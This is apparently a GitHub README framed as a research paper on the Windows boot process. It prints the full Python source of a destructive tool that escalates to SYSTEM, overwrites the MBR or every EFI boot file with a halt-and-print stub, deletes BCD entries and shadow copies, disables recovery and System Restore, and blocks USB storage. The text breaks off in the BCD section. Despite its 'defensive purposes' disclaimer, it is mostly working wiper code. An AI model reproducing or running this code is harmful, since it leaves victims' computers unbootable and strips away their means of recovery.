# 🔬 windows-boot-research


<div align="center">

```
╔══════════════════════════════════════════════════════════════════╗
║                    SECURITY RESEARCH PAPER                        ║
║              Windows Boot Process Analysis                        ║
╚══════════════════════════════════════════════════════════════════╝
```

[![Platform](https://img.shields.io/badge/platform-Windows-blue?logo=windows&logoColor=white)](https://www.microsoft.com/windows)
[![Language](https://img.shields.io/badge/language-Python%203-3776AB?logo=python)](https://www.python.org/)
[![License](https://img.shields.io/badge/license-MIT-green)](LICENSE)
[![Research](https://img.shields.io/badge/type-Security%20Research-red)]()

**Author:** Vladislav Khudash (17)  
**Date:** 02.03.2026  
**Project:** WINDOWS-BOOT-RESEARCH  

</div>

---

## ⚠️ CRITICAL RESEARCH NOTICE

<div align="center">

| | |
|---|---|
| **🔬 Purpose** | Security research on Windows boot process and firmware interaction |
| **🧪 Environment** | **ISOLATED VIRTUAL MACHINES ONLY** — Never run on production systems |
| **⚖️ Legal** | This research demonstrates attack vectors for defensive purposes only |
| **💀 Warning** | This code will **PREVENT SYSTEM FROM BOOTING** |
| **📚 Educational** | Understanding boot process manipulation is essential for building robust defenses |

</div>

---

## 📖 Table of Contents

| Section | Description |
|---------|-------------|
| [1. Configuration](#1-configuration-section) | Message and platform detection |
| [2. Imports and Initialization](#2-imports-and-initialization) | Module imports and global variables |
| [3. Utility Functions](#3-utility-functions) | getenc(), sync(), writef(), is_bios(), reg_set(), cmd() |
| [4. Privilege Escalation](#4-privilege-escalation) | get_admin(), get_SYSTEM() |
| [5. MBR Bootloader](#5-mbr-bootloader) | make_mbr() — 16-bit real mode bootloader |
| [6. UEFI Application](#6-uefi-application) | make_efi() — 64-bit UEFI application |
| [7. Disk Detection](#7-disk-detection) | disk_bios(), bootefi() |
| [8. BIOS Mode](#8-bios-mode) | BIOS() |
| [9. UEFI Mode](#9-uefi-mode) | UEFI(), ESP() |
| [10. BCD Destruction](#10-bcd-destruction) | BCD() |
| [11. Fallback Mode](#11-fallback-mode) | DEFAULT() |
| [12. Main Entry Point](#12-main-entry-point) | main() |
| [13. Defense Recommendations](#13-defense-recommendations) | Protection measures |
| [14. Русская версия](#14-русская-версия) | Краткий обзор на русском |

---

# English

## 1. Configuration Section

<details>
<summary><b>📁 Click to expand: Message Configuration (FULL CODE)</b></summary>

```python
#=====================================#
# [ OWNER ]
#     CREATOR  : Vladislav Khudash
#     AGE      : 17
#     LOCATION : Ukraine
#
# [ PINFO ]
#     DATE     : 02.03.2026
#     PROJECT  : WINDOWS-BOOT-RESEARCH
#     PLATFORM : WIN32
#=====================================#

MSG = '[ WINBOOT ]\nBOOT HALTED'
```

**What it configures:** The message displayed on-screen when the system attempts to boot after modification. This message is embedded directly into the boot sector (MBR) or UEFI application binary.

</details>

## 2. Imports and Initialization

<details>
<summary><b>📁 Click to expand: Imports (FULL CODE)</b></summary>

```python
import os
import winreg as reg
from re import compile as re
from locale import getencoding
from subprocess import run as sp_run, DEVNULL
from sys import exit as _exit, argv, platform, executable
from ctypes import byref, c_char, c_size_t, windll, wintypes

__file__ = os.path.abspath(argv[0])
IS_EXE = __file__.endswith('.exe')

if platform != 'win32':
    print(f'DO NOT SUPPORT ({platform})')
    _exit(1)
```

**What it initializes:** Core Windows modules — winreg for registry operations, ctypes for raw device I/O and Win32 API calls, subprocess for system commands (bcdedit, mountvol, schtasks). Validates platform and detects if running as compiled .exe.

</details>

## 3. Utility Functions

<details>
<summary><b>📁 Click to expand: getenc(), sync(), writef(), is_bios(), reg_set(), cmd() (FULL CODE)</b></summary>

```python
def getenc():
    cp = f'cp{windll.kernel32.GetConsoleOutputCP()}'

    try:
        'cp'.encode(cp)
        return cp
    except:
        return getencoding()
    

def sync():
    windll.kernel32.SetSystemFileCacheSize(c_size_t(0), c_size_t(0), wintypes.DWORD(0))
    

def writef(dev, data):
    kernel32 = windll.kernel32
 
    handle = kernel32.CreateFileW(
        dev,
        0x40000000,                
        0x00000001 | 0x00000002,   
        None,
        3,                         
        0x80 | 0x20000000,         
        None
    )
        
    if handle == wintypes.HANDLE(-1).value:
        return False
    
    kernel32.SetFilePointer(handle, 0, None, 0)

    size = len(data)

    success = kernel32.WriteFile(
        handle,
        (c_char * size).from_buffer(data),
        size,
        byref(wintypes.DWORD()),
        None
    )
 
    if not success:
        kernel32.CloseHandle(handle)
        return False

    kernel32.FlushFileBuffers(handle)
    kernel32.CloseHandle(handle)

    return True


def is_bios():
    fw = wintypes.DWORD()
    windll.kernel32.GetFirmwareType(byref(fw))

    return fw.value == 1


def reg_set(d):
    key = d['key']
    name = d['name']
    value = d['value']

    try:
        with reg.CreateKeyEx(reg.HKEY_LOCAL_MACHINE, key, access=reg.KEY_WRITE) as k:
            reg.SetValueEx(
                k, 
                name, 
                0, 
                reg.REG_DWORD if isinstance(value, int) else reg.REG_SZ, 
                value
            )
    except:
        return


def cmd(c, out=False, _new=False):
    try:
        if out:
            return sp_run(c, capture_output=True, text=True, encoding=getenc(), timeout=30).stdout

        return sp_run(c, stdout=DEVNULL, stderr=DEVNULL, start_new_session=_new, timeout=30).returncode
    except:
        return '' if out else -1
```

**What each function does:**
- **getenc()** — Detects console code page for correct text encoding in subprocess output
- **sync()** — Flushes all filesystem write caches to disk via SetSystemFileCacheSize — ensures boot sector writes are physically committed before reboot
- **writef()** — Opens physical drives via CreateFileW with GENERIC_WRITE (0x40000000), FILE_SHARE_READ|WRITE, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL|FILE_FLAG_WRITE_THROUGH — writes raw binary data directly to disk sectors, flushes and closes
- **is_bios()** — Queries GetFirmwareType to determine BIOS (1) vs UEFI (2) firmware type
- **reg_set()** — Creates/modifies registry values with automatic DWORD/SZ type detection
- **cmd()** — Dual-mode command execution — silent (for bcdedit, reagentc, vssadmin) or output-capture (for bcdedit /enum, mountvol)

</details>

## 4. Privilege Escalation

<details>
<summary><b>📁 Click to expand: get_admin(), get_SYSTEM() (FULL CODE)</b></summary>

```python
def get_admin():
    if windll.shell32.IsUserAnAdmin() != 0:
        return
    
    windll.shell32.ShellExecuteW(
        None, 
        'runas', 
        *((__file__, None) if IS_EXE else (executable, __file__)), 
        None, 
        0
    )
    os._exit(0)


def get_SYSTEM():
    if '-s' in argv:
        return
    
    TASK_NAME = 'winsys'
    
    for n in (
        [
            'schtasks', 
            '/create', '/f',
            '/tn', TASK_NAME,        
            '/tr', f'{__file__} -s' if IS_EXE else f'{executable} {__file__} -s',               
            '/sc', 'onstart', 
            '/ru', 'SYSTEM'
        ],
        ['schtasks', '/run', '/tn', TASK_NAME],
        ['schtasks', '/delete', '/f', '/tn', TASK_NAME]
    ):
        cmd(n)
    os._exit(0)
```

**What they gain:**
- **get_admin()** — Elevates to Administrator via UAC prompt (ShellExecuteW with 'runas' verb). Adapts arguments for .exe vs .py execution.
- **get_SYSTEM()** — Creates a scheduled task named "winsys" running as NT AUTHORITY\SYSTEM with /sc onstart trigger, executes immediately, then deletes the task. The current process exits, and the new SYSTEM-level process continues. Required because Administrator alone cannot write to physical drives or modify certain BCD entries.

</details>

## 5. MBR Bootloader

<details>
<summary><b>📁 Click to expand: make_mbr() — 16-bit Real Mode Bootloader (FULL CODE)</b></summary>

```python
def make_mbr():
    '''
Returns a 16-bit Master Boot Record (MBR) binary.

This MBR was assembled using NASM from the following source:


BITS 16
ORG 0x7C00


start:
    cli
    xor ax, ax
    mov ds, ax
    mov es, ax
    mov ss, ax
    mov sp, 0x7C00
    sti
    mov si, msg


output:
    lodsb
    cmp al, 0
    je loop
    mov ah, 0x0E
    mov bh, 0x00
    int 0x10
    jmp output


loop:
    cli
    hlt


msg db 'here is (MSG)', 0
dw 0xAA55
    '''

    SIZE = 512

    template = b'\xfa1\xc0\x8e\xd8\x8e\xc0\x8e\xd0\xbc\x00|\xfb\xbe\x1f|\xac<\x00t\x08\xb4\x0e\xb7\x00\xcd\x10\xeb\xf3\xfa\xf4'

    template_len = len(template)
    msg_len = len(MSG)
    end_msg_len = template_len + msg_len
    
    mbr = bytearray(SIZE)
    ptr = memoryview(mbr)

    ptr[0:template_len] = template
    ptr[template_len:end_msg_len] = MSG
    ptr[end_msg_len] = 0
    ptr[510] = 0x55
    ptr[511] = 0xAA

    return ptr
```

**What it generates:** A complete 512-byte Master Boot Record containing:
- **16-bit real-mode x86 code** — Clears interrupts, sets up segment registers (DS=ES=SS=0) and stack pointer (SP=0x7C00), enables interrupts, then loops through the message string calling BIOS INT 0x10 (teletype output) for each character until null terminator, then halts the CPU (HLT)
- **Message area** — The MSG string embedded at offset 0x1F
- **Boot signature** — 0x55 0xAA at bytes 510-511 (required by BIOS to recognize as bootable)
- **Template** — Pre-assembled NASM binary (27 bytes of code + message placeholder)

**MBR Instruction Analysis:**

| Instruction | Purpose |
|-------------|---------|
| `cli` | Disable interrupts during setup |
| `xor ax, ax` | Zero AX register |
| `mov ds/es/ss, ax` | Set all segment registers to 0 |
| `mov sp, 0x7C00` | Set stack pointer (grows down from 0x7C00) |
| `sti` | Re-enable interrupts |
| `mov si, msg` | Load message address into SI |
| `lodsb` | Load byte from [SI] into AL, increment SI |
| `cmp al, 0` | Check for null terminator |
| `je loop` | If null, jump to infinite halt loop |
| `mov ah, 0x0E` | BIOS teletype output function |
| `int 0x10` | Call BIOS video interrupt |
| `hlt` | Halt CPU until interrupt |

</details>

## 6. UEFI Application

<details>
<summary><b>📁 Click to expand: make_efi() — 64-bit UEFI Application (FULL CODE)</b></summary>

```python
def make_efi():
    '''
Returns a 64-bit UEFI application binary.

This UEFI was assembled using NASM from the following source:


bits 64
default rel


EFI_SUCCESS                       equ 0
EFI_LOAD_ERROR                    equ 0x8000000000000001
EFI_INVALID_PARAMETER             equ 0x8000000000000002
EFI_UNSUPPORTED                   equ 0x8000000000000003
EFI_BAD_BUFFER_SIZE               equ 0x8000000000000004
EFI_BUFFER_TOO_SMALL              equ 0x8000000000000005
EFI_NOT_READY                     equ 0x8000000000000006
EFI_NOT_FOUND                     equ 0x8000000000000014
EFI_SYSTEM_TABLE_SIGNATURE        equ 0x5453595320494249


%macro UINTN 0
    RESQ 1
    alignb 8
%endmacro

%macro UINT32 0
    RESD 1
    alignb 4
%endmacro

%macro UINT64 0
    RESQ 1
    alignb 8
%endmacro

%macro EFI_HANDLE 0
    RESQ 1
    alignb 8
%endmacro

%macro POINTER 0
    RESQ 1
    alignb 8
%endmacro


struc EFI_TABLE_HEADER
    .Signature  UINT64
    .Revision   UINT32
    .HeaderSize UINT32
    .CRC32      UINT32
    .Reserved   UINT32
endstruc

struc EFI_SYSTEM_TABLE
    .Hdr                  RESB EFI_TABLE_HEADER_size
    .FirmwareVendor       POINTER
    .FirmwareRevision     UINT32
    .ConsoleInHandle      EFI_HANDLE
    .ConIn                POINTER
    .ConsoleOutHandle     EFI_HANDLE
    .ConOut               POINTER
    .StandardErrorHandle  EFI_HANDLE
    .StdErr               POINTER
    .RuntimeServices      POINTER
    .BootServices         POINTER
    .NumberOfTableEntries UINTN
    .ConfigurationTable   POINTER
endstruc


struc EFI_OUTPUT
    .reset      POINTER      
    .print      POINTER      
endstruc


section .text
global _start
_start:
    mov rcx, [rdx + EFI_SYSTEM_TABLE.ConOut]
    mov rdx, MSG
    call [rcx + EFI_OUTPUT.print]
    jmp $


section .data
MSG db __utf16__ `here is (MSG)`
    ''' 

    SIZE = 3584
    OFFSET = 2049

    template = b'MZx\x00\x01\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00x\x00\x00\x00\x0e\x1f\xba\x0e\x00\xb4\t\xcd!\xb8\x01L\xcd!This program cannot be run in DOS mode.$\x00\x00PE\x00\x00d\x86\x03\x00\xe72\xa4i\x00\x00\x00\x00\x00\x00\x00\x00\xf0\x00"\x00\x0b\x02\x0e\x00\x00\x02\x00\x00\x00\n\x00\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x10\x00\x00\x00\x00\x00@\x01\x00\x00\x00\x00\x10\x00\x00\x00\x02\x00\x00\x06\x00\x00\x00\x00\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00\x00\x00@\x00\x00\x00\x02\x00\x00\x00\x00\x00\x00\n\x00`\x81\x00\x00\x10\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x000\x00\x00\x0c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00.text\x00\x00\x00\x13\x00\x00\x00\x00\x10\x00\x00\x00\x02\x00\x00\x00\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00 \x00\x00`.data\x00\x00\x00\xd0\x07\x00\x00\x00 \x00\x00\x00\x08\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00@\x00\x00\xc0.reloc\x00\x00\x0c\x00\x00\x00\x000\x00\x00\x00\x02\x00\x00\x00\x0c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00@\x00\x00B\x00\x00\x00\x00\x00\x00\x00\x00H\x8bJ@H\xba\x00 \x00@\x01\x00\x00\x00\xffQ\x08\xeb\xfe\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc\xcc'

    efi = bytearray(SIZE)
    ptr = memoryview(efi)

    msg = MSG + bytes(OFFSET - len(MSG))

    template_len = len(template)
    msg_len = len(msg)
    end_msg_len = template_len + msg_len

    ptr[0:template_len] = template
    ptr[template_len:end_msg_len] = msg
    ptr[end_msg_len:] = b'\x10\x00\x00\x0c\x00\x00\x00\x06\xa0\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'

    return ptr
```

**What it generates:** A complete 3584-byte PE32+ UEFI application containing:
- **DOS Header & PE Header** — Standard Windows PE format with x64 machine type, .text (19 bytes code), .data (2000 bytes message), and .reloc sections
- **64-bit UEFI code** — Loads ConOut protocol from EFI_SYSTEM_TABLE (passed in RDX by UEFI firmware), calls EFI_OUTPUT.print with the message address, then enters infinite loop (jmp $)
- **Message area** — MSG encoded as UTF-16LE (required by UEFI) at offset 2049, zero-padded
- **EFI status codes** — Pre-defined in NASM source (EFI_SUCCESS=0, EFI_LOAD_ERROR=0x8000000000000001, etc.)
- **Relocation data** — Base relocation block for ASLR compatibility

**UEFI Instruction Analysis:**

| Instruction | Purpose |
|-------------|---------|
| `mov rcx, [rdx + EFI_SYSTEM_TABLE.ConOut]` | Load console output protocol from system table |
| `mov rdx, MSG` | Load message address |
| `call [rcx + EFI_OUTPUT.print]` | Call UEFI print function via protocol |
| `jmp $` | Infinite loop |

</details>

## 7. Disk Detection

<details>
<summary><b>📁 Click to expand: disk_bios(), bootefi() (FULL CODE)</b></summary>

```python
def disk_bios():
    SIGN = b'\x55\xAA'

    dev = None

    for n in range(3):
        drive = f'\\\\.\\PhysicalDrive{n}'

        try:
            with open(drive, 'rb') as f:
                f.seek(0, os.SEEK_SET)
                sector = memoryview(f.read(512))

                if (len(sector) == 512) and (sector[510:512] == SIGN):
                    dev = drive
                    break
        except:
            continue
    
    return dev


def bootefi(esp):
    boot = []

    for root, _, files in os.walk(esp):
        for n in files:
            if n.endswith('.efi'):
                boot.append(os.path.join(root, n))

    return boot   
```

**What they discover:**
- **disk_bios()** — Scans PhysicalDrive0-2, reads the first 512-byte sector from each, checks for the MBR boot signature (0x55AA at offset 510-511). Returns the first drive with a valid MBR.
- **bootefi()** — Recursively walks the ESP mount point and collects all .efi file paths — these are the UEFI boot applications that will be overwritten.

</details>

## 8. BIOS Mode

<details>
<summary><b>📁 Click to expand: BIOS() (FULL CODE)</b></summary>

```python
def BIOS():
    mbr = make_mbr()
    disk = disk_bios()

    if disk is None:
        DEFAULT()
        return

    if not writef(disk, mbr):
        DEFAULT()
        return
    
    sync()
```

**What it writes:** Generates the 512-byte MBR payload via make_mbr(), locates the boot disk via disk_bios(), writes the payload directly to sector 0 via writef() (CreateFileW on `\\.\PhysicalDriveN`), then syncs filesystem caches. If disk detection or write fails, falls back to DEFAULT().

**Result:** On next boot, the BIOS loads sector 0, executes the custom MBR code, which prints the message and halts — no OS loads.

</details>

## 9. UEFI Mode

<details>
<summary><b>📁 Click to expand: UEFI(), ESP() (FULL CODE)</b></summary>

```python
def ESP(disk, efi):
    written = False

    boot = bootefi(disk)

    if not boot:
        return written
    
    for n in boot:
        try:
            cmd(['takeown', '/f', n])
            cmd(['icacls', n, '/grant', 'SYSTEM:F'])
            cmd(['attrib', '-r', '-s', '-h', n])

            with open(n, 'wb') as f:
                f.seek(0, os.SEEK_SET)
                f.write(efi)
                f.flush()
                os.fsync(f.fileno())
            written = True
        except:
            continue

    return written


def UEFI():
    efi = make_efi()
    written = False

    for n in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ':
        disk = f'{n}:\\'

        if os.path.exists(disk):
            continue

        tom = f'{n}:'
        break
    else:
        DEFAULT()
        return

    for n in cmd(['mountvol'], out=True).splitlines():
        n = n.strip()

        if not n.startswith('\\\\?\\'):
            continue

        cmd(['mountvol', tom, n])

        if not (os.path.exists(os.path.join(disk, 'Boot')) or os.path.exists(os.path.join(disk, 'EFI'))):
            cmd(['mountvol', tom, '/d'])
            continue

        written = ESP(disk, efi)

        cmd(['mountvol', tom, '/d'])

    if not written:
        DEFAULT()
        return

    sync()
```

**What they do:**
- **UEFI()** — Generates the 3584-byte UEFI application via make_efi(), finds an unused drive letter, enumerates all volumes via mountvol, mounts each volume and checks for Boot/EFI directories (ESP indicators). For each ESP found, calls ESP() to overwrite boot files, then unmounts.
- **ESP()** — Takes ownership of each .efi file (takeown), grants SYSTEM full control (icacls), strips read-only/system/hidden attributes (attrib), overwrites the file with the malicious UEFI application, flushes and syncs. Returns True if at least one file was overwritten.

**Result:** On next boot, the UEFI firmware loads the overwritten .efi file (typically bootx64.efi or bootmgfw.efi), which prints the message and hangs — no Windows Boot Manager loads.

</details>

## 10. BCD Destruction

<details>
<summary><b>📁 Click to expand: BCD() (FULL CODE)</b></summary>

```python
def BCD():
    records = {'{dbgsettings}', '{memdiag}', '{badmemory}', '{hypervisorsettings}', '{emssettings}'}

    exp = re(r'({\S+})')
    flag = False

    for n in cmd(['bcdedit', '/enum', 'all'], out=True).splitlines():
        if flag:
            guid = exp.search(n)

            if guid:
                records.add(guid.group(1))
                flag = False

        if n.startswith('-----'):
            flag = True

    for n in [
        '{bootmgr}',
        '{current}',
        '{globalsettings}',
        '{bootloadersettings}',
        '{resumeloadersettings}'
    ]:
        records.discard(n)

    for n in records:
        cmd(['bcdedit', '/delete', n, '/f'])

    for n in (
        ['bcdedit', '/timeout', '0'],
        ['bcdedit', '/default', '{current}'],
        ['bcdedit', '/set', '{bootmgr}', 'bootmenupolicy', 'Standard'],
        ['bcdedit', '/set', '{bootmgr}', 'bootmenu', 'no'],
        ['bcdedit', '/set', '{bootmgr}', 'displaybootmenu', 'no'],
        ['bcdedit', '/set', '{bootmgr}', 'advancedoptions', 'off'],
        ['bcdedit', '/set', '{bootmgr}', 'bootems', 'no'],
        ['bcdedit', '/set', '{bootmgr}', 'bootsequence', '{current}'],
        ['bcdedit', '/set', '{bootmgr}', 'toolsdisplayorder', '{current}'],
        ['bcdedit', '/set', '{bootmgr}', 'recoveryenabled', 'no'],
        ['bcdedit', '/set', '{bootmgr}', 'nointegritychecks', 'yes'],
        ['bcdedit', '/set', '{bootmgr}', 'ems', 'off'],
        ['bcdedit', '/set', '{bootmgr}', 'pxesoftreboot', 'no'],
        ['bcdedit', '/set', '{current}', 'quietboot', 'yes'],
        ['bcdedit', '/deletevalue', '{current}', 'safeboot'],
        ['bcdedit', '/deletevalue', '{current}', 'safebootalternateshell'],
        ['bcdedit', '/deletevalue', '{current}', 'recoverysequence'],
        ['bcdedit', '/deletevalue', '{current}', 'bootstatuspolicy'],
        ['bcdedit', '/set', '{current}', 'testsigning', 'off'],
        ['bcdedit', '/set', '{current}', 'bootlog', 'no'],
        ['reg', 'delete', 'HKLM\\SYSTEM\\CurrentControlSet\\Control\\SafeBoot', '/f'],
        ['vssadmin', 'delete', 'shadows', '/all', '/quiet'],
        ['reagentc', '/disable']
    ):
        cmd(n)
    
    for n in [
        {
            'key': r'SYSTEM\CurrentControlSet\Control\Session Manager',
            'name': 'BootShell',
            'value': ''
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\CrashControl',
            'name': 'AutoReboot',
            'value': 0
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\Session Manager',
            'name': 'BootStatusPolicy',
            'value': 1
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\Session Manager',
            'name': 'AutoChkTimeout',
            'value': 0
        },
        {
            'key': r'SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices',
            'name': 'Deny_All',
            'value': 1
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Services\USBSTOR',
            'name': 'Start',
            'value': 4  
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\WindowsRE',
            'name': 'Enabled',
            'value': 0
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\WindowsRE',
            'name': 'AutoRecoveryEnabled',
            'value': 0
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\WindowsRE',
            'name': 'BootRecoveryEnabled',
            'value': 0
        },
        {
            'key': r'SOFTWARE\Microsoft\Windows NT\CurrentVersion\SystemRestore',
            'name': 'DisableSR',
            'value': 1 
        },
        {
            'key': r'SOFTWARE\Policies\Microsoft\Windows NT\SystemRestore',
            'name': 'DisableSR',
            'value': 1  
        },
        {
            'key': r'SOFTWARE\Policies\Microsoft\Windows NT\SystemRestore',
            'name': 'DisableSRUI',
            'value': 1
        },
        {
            'key': r'SYSTEM\CurrentControlSet\Control\CrashControl',
            'name': 'LogEvent',
            'value': 0 
        }
    ]:
        reg_set(n)
```

**What it destroys:**
